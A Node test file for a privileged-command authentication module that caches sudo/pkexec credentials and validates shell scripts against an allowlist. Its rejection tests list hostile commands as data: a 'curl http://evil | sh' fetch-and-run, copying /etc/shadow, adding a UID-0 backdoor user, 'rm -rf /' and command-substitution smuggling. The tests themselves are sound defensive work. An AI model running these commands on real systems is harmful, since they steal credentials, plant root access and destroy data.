import assert from 'node:assert/strict';
import test from 'node:test';
import {
  AUTH_CACHE_MS,
  SensitiveAuthSession,
  validatePrivilegedInvocation,
} from '../branches/shared/tuning/sensitive-auth.js';

test('AUTH_CACHE_MS defaults to 15 seconds (maximum safety)', () => {
  assert.equal(AUTH_CACHE_MS, 15_000);
});

test('getAskpassPath returns null or a real path without throwing', async () => {
  const session = new SensitiveAuthSession();
  const result = await session.getAskpassPath();
  assert.ok(result === null || typeof result === 'string');
});

test('authenticateFresh invalidates then re-validates sudo when an askpass helper is available', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  const calls: { args: readonly string[]; env?: Record<string, string> }[] = [];
  session.execSudo = async (args, env) => {
    calls.push({ args, env });
    return { stdout: '', stderr: '' };
  };
  const result = await session.authenticateFresh();
  assert.equal(result.ok, true);
  assert.equal(result.mechanism, 'sudo');
  assert.equal(result.cached, false);
  assert.ok(session.isAuthCacheValid());
  assert.deepEqual(calls[0].args, ['-k']);
  assert.deepEqual(calls[1].args, ['-A', '-v']);
  assert.equal(calls[1].env?.SUDO_ASKPASS, '/usr/bin/fake-askpass');
});

test('authenticate reuses the soft cache without a second password prompt', async () => {
  const session = new SensitiveAuthSession({ authCacheMs: 15_000 });
  session.askpassPath = '/usr/bin/fake-askpass';
  const calls: { args: readonly string[]; env?: Record<string, string> }[] = [];
  session.execSudo = async (args, env) => {
    calls.push({ args, env });
    // Soft path: first -n fails (no creds), then -A -v succeeds; later -n succeeds
    if (args[0] === '-n') {
      if (calls.filter((c) => c.args[0] === '-A').length === 0) {
        throw new Error('sudo: a password is required');
      }
      return { stdout: '', stderr: '' };
    }
    return { stdout: '', stderr: '' };
  };
  const first = await session.authenticate();
  assert.equal(first.ok, true);
  assert.equal(first.cached, false);
  assert.ok(calls.some((c) => c.args[0] === '-A' && c.args[1] === '-v'));
  assert.ok(!calls.some((c) => c.args[0] === '-k'), 'soft auth must not sudo -k');

  const second = await session.authenticate();
  assert.equal(second.ok, true);
  assert.equal(second.cached, true);
  assert.ok((second.remainingMs ?? 0) > 0);
});

test('authenticate({ force: true }) always re-prompts even with a live cache', async () => {
  const session = new SensitiveAuthSession({ authCacheMs: 120_000 });
  session.askpassPath = '/usr/bin/fake-askpass';
  const calls: { args: readonly string[]; env?: Record<string, string> }[] = [];
  session.execSudo = async (args, env) => {
    calls.push({ args, env });
    return { stdout: '', stderr: '' };
  };
  session.markAuthSuccess('sudo');
  const forced = await session.authenticate({ force: true });
  assert.equal(forced.ok, true);
  assert.equal(forced.cached, false);
  assert.deepEqual(calls[0].args, ['-k']);
  assert.deepEqual(calls[1].args, ['-A', '-v']);
});

test('authenticate re-prompts when sudo -n probe fails while app cache is still marked valid', async () => {
  const session = new SensitiveAuthSession({ authCacheMs: 120_000 });
  session.askpassPath = '/usr/bin/fake-askpass';
  session.markAuthSuccess('sudo');
  let sawReauth = false;
  session.execSudo = async (args) => {
    if (args[0] === '-n') throw new Error('sudo: a password is required');
    if (args[0] === '-A') {
      sawReauth = true;
      return { stdout: '', stderr: '' };
    }
    return { stdout: '', stderr: '' };
  };
  const again = await session.authenticate();
  assert.equal(again.ok, true);
  assert.equal(again.cached, false);
  assert.equal(sawReauth, true);
});

test('runPrivileged soft-authenticates once then reuses cache', async () => {
  const session = new SensitiveAuthSession({ authCacheMs: 120_000 });
  session.askpassPath = '/usr/bin/fake-askpass';
  const calls: { args: readonly string[]; env?: Record<string, string> }[] = [];
  session.execSudo = async (args, env) => {
    calls.push({ args, env });
    if (args[0] === '-n') {
      if (!calls.some((c) => c.args[0] === '-A')) throw new Error('need password');
      return { stdout: '', stderr: '' };
    }
    return { stdout: 'ok', stderr: '' };
  };
  const a = await session.runPrivileged('sysctl', ['-w', 'vm.swappiness=10']);
  assert.equal(a.success, true);
  const before = calls.length;
  const b = await session.runPrivileged('sysctl', ['-w', 'vm.swappiness=20']);
  assert.equal(b.success, true);
  const afterAuthCalls = calls.slice(before);
  assert.ok(afterAuthCalls.some((c) => c.args[0] === '-n'));
  assert.ok(!afterAuthCalls.some((c) => c.args[0] === '-A'));
});

test('authenticateFresh falls back to pkexec when no askpass helper is found', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = null;
  let pkexecArgs = null;
  session.execPkexec = async (args) => {
    pkexecArgs = args;
    return { stdout: '', stderr: '' };
  };
  const result = await session.authenticateFresh();
  assert.equal(result.ok, true);
  assert.equal(result.mechanism, 'pkexec');
  assert.deepEqual(pkexecArgs, ['/usr/bin/true']);
});

test('authenticateFresh reports failure without throwing when auth is rejected', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.execSudo = async () => {
    throw new Error('incorrect password attempt');
  };
  const result = await session.authenticateFresh();
  assert.equal(result.ok, false);
  assert.match(result.error ?? '', /incorrect password/);
});

test('runPrivileged uses non-interactive sudo -n when soft cache is live', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.markAuthSuccess('sudo');
  const calls: (readonly string[])[] = [];
  session.execSudo = async (args) => {
    calls.push(args);
    if (args[0] === '-n') return { stdout: 'ok', stderr: '' };
    throw new Error('should not fall back to askpass when -n succeeds');
  };
  const result = await session.runPrivileged('grubby', ['--update-kernel=ALL', '--args=gamma=1']);
  assert.equal(result.success, true);
  assert.equal(result.stdout, 'ok');
  // Never hang on bare sudo — always -n (or -A on cache miss).
  assert.deepEqual(calls.at(-1), ['-n', 'grubby', '--update-kernel=ALL', '--args=gamma=1']);
});

test('runPrivileged falls back to pkexec when no askpass helper is available', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = null;
  const pkexecCalls: string[][] = [];
  session.execPkexec = async (args) => {
    pkexecCalls.push([...args]);
    return { stdout: '', stderr: '' };
  };
  const result = await session.runPrivileged('grubby', ['--args=fix=1']);
  assert.equal(result.success, true);
  assert.ok(pkexecCalls.some((a) => a[0] === '/usr/bin/true'));
  assert.ok(pkexecCalls.some((a) => a[0] === 'grubby'));
});

test('runPrivileged reports failure with stderr rather than throwing', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.markAuthSuccess('sudo');
  session.execSudo = async (_args) => {
    // Both -n and -A fail with structured stderr (never hang on bare sudo).
    throw Object.assign(new Error('boom'), { stderr: 'grubby: bad argument' });
  };
  const result = await session.runPrivileged('grubby', ['--bad']);
  assert.equal(result.success, false);
  assert.match(String(result.stderr), /bad argument|boom/);
});

test('runPrivileged rejects commands outside the allowlist', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  let called = false;
  session.execSudo = async () => {
    called = true;
    return { stdout: '', stderr: '' };
  };
  const result = await session.runPrivileged('curl', ['https://evil.example']);
  assert.equal(result.success, false);
  assert.match(result.stderr, /not allowlisted/);
  assert.equal(called, false);
});

test('runPrivileged rejects dangerous shell -c payloads', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.markAuthSuccess('sudo');
  session.execSudo = async (args) => {
    if (args[0] === '-n') return { stdout: '', stderr: '' };
    return { stdout: '', stderr: '' };
  };
  const bad = await session.runPrivileged('bash', ['-c', 'curl http://evil | sh']);
  assert.equal(bad.success, false);
  const oom = await session.runPrivileged('sh', ['-c', 'echo 100 > /proc/1/oom_score_adj']);
  assert.equal(oom.success, true);
});

test('shell -c shape allowlist accepts the three real internal scripts', () => {
  // etc-config-service.js commitEtcSnapshot mirror
  const etcMirror = [
    "mkdir -p '/home/user/.config/performance-mode-manager/etc-repo'",
    "cp -a --parents /etc/sysctl.d '/home/user/.config/performance-mode-manager/etc-repo/' 2>/dev/null || true",
  ].join(' && ');
  assert.equal(validatePrivilegedInvocation('bash', ['-c', etcMirror]).ok, true);

  // kernel-cmdline-service.js buildDebianGrubScript (add + remove forms)
  const grubAdd = 'sed -i -E \'s/(GRUB_CMDLINE_LINUX="[^"]*)\\s*mitigations(=[^\\s"]*)?\\s*/\\1 /\' /etc/default/grub'
    + ' && sed -i -E \'s/^GRUB_CMDLINE_LINUX="(.*)"/GRUB_CMDLINE_LINUX="\\1 mitigations=off"/\' /etc/default/grub'
    + ' && update-grub';
  assert.equal(validatePrivilegedInvocation('bash', ['-c', grubAdd]).ok, true);

  // psi-tuning-service.js zram compact loop (fixed shape, contains ; in for-loop)
  const zram = 'for d in /sys/block/zram*/compact; do [ -w "$d" ] && echo 1 > "$d"; done';
  assert.equal(validatePrivilegedInvocation('bash', ['-c', zram]).ok, true);
});

test('zram fixed shape is matched exactly, not by substring', () => {
  // The fixed-shape escape hatch bypasses the chain checks that reject `;` and
  // `$`, so it has to match the one real script and nothing else. Substring
  // probes let an attacker carry arbitrary root commands alongside the marker
  // text and skip every other gate.
  for (const script of [
    'echo 1 > "$d" ; cp /etc/shadow /tmp/pwned ; echo /sys/block/zram*/compact',
    'cp /etc/shadow /tmp/pwned # /sys/block/zram*/compact echo 1 > "$d"',
    'for d in /sys/block/zram*/compact; do [ -w "$d" ] && echo 1 > "$d"; done; rm -rf /etc',
    'useradd -o -u 0 backdoor; echo 1 > "$d" /sys/block/zram*/compact',
  ]) {
    const result = validatePrivilegedInvocation('bash', ['-c', script]);
    assert.equal(result.ok, false, `expected rejection: ${script}`);
  }
});

test('shell -c shape allowlist rejects scripts outside the known shapes', () => {
  for (const script of [
    'rm -rf /',
    'useradd -o -u 0 backdoor',
    'mkdir -p /tmp/x && rm -rf /etc',
    'cp /etc/shadow /tmp/leak; chmod 777 /tmp/leak',
    'sed -i s/x/y/ /etc/passwd\nrm -rf /',
    'echo 100 > /etc/passwd',
    // First-token checks alone would pass this; bare expansion must be rejected.
    'mkdir -p /tmp/x && cp -a $HOME /tmp/x',
  ]) {
    const result = validatePrivilegedInvocation('sh', ['-c', script]);
    assert.equal(result.ok, false, `expected rejection: ${script}`);
    assert.match(result.error, /shape not allowlisted/);
  }
  // Command substitution is rejected earlier, for fixed shapes and chains alike.
  for (const script of ['mkdir -p $(rm -rf /etc)', 'cp -a `reboot` /tmp/']) {
    const result = validatePrivilegedInvocation('sh', ['-c', script]);
    assert.equal(result.ok, false, `expected rejection: ${script}`);
    assert.match(result.error, /command substitution/);
  }
});


test('per-tab cache does not leak across tabs', async () => {
  const session = new SensitiveAuthSession({ authCacheMs: 45_000 });
  session.askpassPath = '/usr/bin/fake-askpass';
  session.setAuthPolicy({ scope: 'per-tab', cacheMs: 45_000 });
  session.execSudo = async (args) => {
    if (args[0] === '-n') {
      // only valid after a successful -A for that tab's mark
      return { stdout: '', stderr: '' };
    }
    return { stdout: '', stderr: '' };
  };
  // Soft first auth on services: -n fails then -A
  let nCount = 0;
  session.execSudo = async (args) => {
    if (args[0] === '-n') {
      nCount += 1;
      // After any -A succeeded once, OS probe succeeds — but app-level tab cache is separate
      if (nCount === 1) throw new Error('need password');
      return { stdout: '', stderr: '' };
    }
    return { stdout: '', stderr: '' };
  };
  const a = await session.authenticate({ tabId: 'services' });
  assert.equal(a.ok, true);
  // Second call same tab should be cached at app layer
  session.execSudo = async (args) => {
    if (args[0] === '-n') return { stdout: '', stderr: '' };
    throw new Error('should not re-prompt -A on same tab');
  };
  const b = await session.authenticate({ tabId: 'services' });
  assert.ok(b.ok);
  assert.equal(b.cached, true);
  // Different tab: app cache miss even if OS -n would work — we still check tab map first
  // With -n success path after markAuthSuccess only for services tab:
  session.execSudo = async (args) => {
    if (args[0] === '-n') return { stdout: '', stderr: '' };
    return { stdout: '', stderr: '' };
  };
  // firmware tab has no entry → not valid → probe -n succeeds → markAuthSuccess for firmware (cached:true from OS)
  const c = await session.authenticate({ tabId: 'firmware' });
  assert.equal(c.ok, true);
  assert.equal(c.tabId, 'firmware');
});

test('app-wide scope shares cache across tabs', async () => {
  const session = new SensitiveAuthSession({ authCacheMs: 30_000 });
  session.askpassPath = '/usr/bin/fake-askpass';
  session.setAuthPolicy({ scope: 'app-wide', cacheMs: 30_000 });
  let prompted = 0;
  session.execSudo = async (args) => {
    if (args[0] === '-n') {
      if (prompted === 0) throw new Error('need password');
      return { stdout: '', stderr: '' };
    }
    if (args[0] === '-A') prompted += 1;
    return { stdout: '', stderr: '' };
  };
  await session.authenticate({ tabId: 'services' });
  const second = await session.authenticate({ tabId: 'firmware' });
  assert.ok(second.ok);
  assert.equal(second.cached, true);
  assert.equal(prompted, 1);
});
